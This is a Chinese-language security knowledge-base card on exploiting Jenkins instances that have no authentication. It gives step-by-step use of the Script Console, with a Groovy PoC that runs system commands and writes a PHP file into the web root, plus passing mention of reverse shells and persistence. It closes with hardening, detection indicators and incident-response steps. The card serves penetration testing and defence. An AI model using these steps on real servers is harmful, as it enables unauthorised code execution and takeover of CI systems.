---
id: web-java-component-jenkins-unauth-manage-script-console-rce
title: Jenkins 未启用安全认证（未授权 /manage）：Script Console Groovy 直接执行命令并写 webshell
type: scenario
domain: web
path: web/java/component
technique: jenkins-unauth-script-console-groovy-rce
tags:
- jenkins
- java
- ci-cd
- unauthorized
- script-console
- groovy
- rce
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1277
  verified_at: '2026-12-14T23:53:47+08:00'
  notes: 已对照原文与 61 张本地图片（图 27-34）核对：Jenkins 1.621 未启用安全域，/manage 匿名可进，Script Console 执行 println "whoami".execute().text 返回 jenkins，new File("/var/www/html/shell.php").write('<?php phpinfo(); ?>') 落盘后访问成功（图34）；1.621 为测试环境版本，原文未标注受影响版本，无 affected_versions；其余未授权服务场景已由既有卡覆盖；dedup=1 为自身匹配，6 条 related 均不同入口
url: /docs/web/java/component/web-java-component-jenkins-unauth-manage-script-console-rce/
draft: false
kb_aliases:
- Jenkins 未授权访问
- Jenkins 未授权访问漏洞
- Jenkins Script Console RCE
- Jenkins 脚本命令行
- /manage 无认证
- Jenkins Groovy 命令执行
---

## 一句话结论

Jenkins 未配置安全域（安装后未启用身份验证，旧版如 1.621 默认状态）时，`/manage` 管理页匿名可访问，页面会警告“不安全的 Jenkins 允许网络上的任何人以你的身份访问程序”；进入「脚本命令行」（Script Console）即可用 Groovy 在 Jenkins 进程权限下执行系统命令（`println "whoami".execute().text`），或直接 `new File(...).write(...)` 写 webshell，等价于服务器命令执行。

## 原理

- **没有安全域即匿名管理员**：Jenkins 的鉴权依赖 Security Realm 与授权策略；未配置时（早期版本默认，或人为关闭）所有访问者都拥有管理员权限，`/manage`、`/script` 等管理接口无需登录即可使用。
- **Script Console 是 Groovy 执行入口**：`/manage` → 「脚本命令行」（URL 通常为 `/script`）接受任意 Groovy 脚本并在 Jenkins JVM 中执行，`"cmd".execute()` 调用 Runtime.exec 运行系统命令，`new File(path).write(...)` 写文件；语句以 `println` 输出到页面 Result。
- **权限边界**：代码以运行 Jenkins 的服务账号（原文为 `jenkins` 用户）执行；写 webshell 到 Web 根需该用户对目标目录有写权限（原文 /var/www/html 可写），随后访问 shell.php 即执行 PHP，获得 Web 服务器上下文控制权。
- **页面告警特征**：`/manage` 顶部提示“不安全的Jenkins允许网络上的任何人以你的身份访问程序”（英文 “Jenkins is insecure...”）——这是缺省无认证/匿名管理的直接标志。

## 触发条件

- Jenkins 未启用安全认证（未配置 Security Realm/授权策略，或匿名用户被授予管理/执行脚本权限），`/manage` 或 `/script` 可直接访问。
- Jenkins 端口（常见 8080）对攻击者可达（公网暴露或内网可达）。
- 运行 Jenkins 的账号对某个 Web 可写目录有权限（写 webshell 时），或只需命令执行则直接可读文件/反弹 shell。
- 若 Jenkins 已配置登录且匿名受限，则需另寻入口（弱口令、漏洞等）。

## 利用步骤

1. 访问 `http://<target>:8080/`，发现 Jenkins 面板；访问 `/manage`，若无需登录即进入并出现“不安全的 Jenkins”告警，说明安全域未启用。
2. 打开「脚本命令行」（Script Console，`/script`）：`http://<target>:8080/script`。
3. 执行命令确认权限：`println "whoami".execute().text` → 返回 `jenkins`（或运行 Jenkins 的服务账号）。
4. 写 webshell：确认 Web 根路径（如 /var/www/html），在脚本命令行执行 `new File("/var/www/html/shell.php").write('<?php phpinfo(); ?>');`。
5. 访问 `http://<target>/shell.php` 验证（原文回显 PHP 7.3.6 phpinfo）。
6. 也可在 Script Console 中直接读文件、反弹 shell 或创建管理员账号持久化。

## PoC

```groovy
// 命令执行（Script Console -> Result 输出）
println "whoami".execute().text

// 写 webshell（需 Jenkins 运行用户对目标目录有写权限）
new File("/var/www/html/shell.php").write('<?php phpinfo(); ?>');
```

```text
# 入口
http://<target>:8080/manage
http://<target>:8080/script        # 脚本命令行
# 访问落地文件
http://<target>/shell.php
```

说明：原文实测 Jenkins 1.621（环境版本，不代表受影响版本区间），`/manage` 无认证直接访问，脚本命令行 `whoami` 返回 jenkins，写入 /var/www/html/shell.php 后访问得到 phpinfo。旧版/未启用安全域的 Jenkins 才成立；已配置认证的 Jenkins 需另寻入口。

## 变体与关联

- **已认证/其他入口的 Script Console 利用**：管理员 Script Console 读取 master.key 解密凭据见 [[web-java-component-jenkins-script-console-master-key-credential-decrypt]]；Script Console 批量向 agent 下发 Groovy 见 [[web-java-component-jenkins-remotingdiagnostics-agent-groovy-spray]]；创建隐藏管理员账号见 [[web-java-component-jenkins-hudson-private-security-realm-hidden-account]]。
- **未授权其他路径**：Jenkins 路由 ACL 绕过（CVE-2018-1000861 等）见 [[web-java-component-jenkins-cve-2018-1000861-stapler-route-acl-groovy-sandbox-bypass]]；Jenkins CLI 未授权反序列化见 [[code-analysis-cve-2017-1000353-jenkins-cli-full-duplex-unauth-deserialization]]；初始管理员口令泄露见 [[pentest-initial-access-jenkins-initial-admin-password-file-read]]。
- **边界**：启用安全域并限制匿名权限、`/manage`/`/script` 需管理员登录、或 Jenkins 进程用户对 Web 目录无写权限时，对应写 webshell 步骤失败（仍可执行命令）。

## 检测与防御

- **加固**：启用 Security Realm 与授权策略（如 Jenkins 自带用户数据库 + 最小权限 role），禁止匿名用户；Setup Wizard 完成管理员初始化；不将 Jenkins 直接暴露公网，限制来源 IP；必要时禁用 Script Console 或限制给管理员。
- **检测**：`/manage`、`/script` 或 `/scriptText` 被匿名/异常来源访问；`/manage` 页面出现“不安全的 Jenkins”告警；Script Console 执行记录出现 `execute()`、`new File(`、`Runtime`、`ProcessBuilder` 等 Groovy 特征；Jenkins 进程用户创建异常文件或子进程（`whoami`、shell、nc）。
- **应急**：确认无认证后立即启用安全域并重置凭据，排查 Script Console 访问日志与新建账号/文件，清除 webshell 与持久化项。
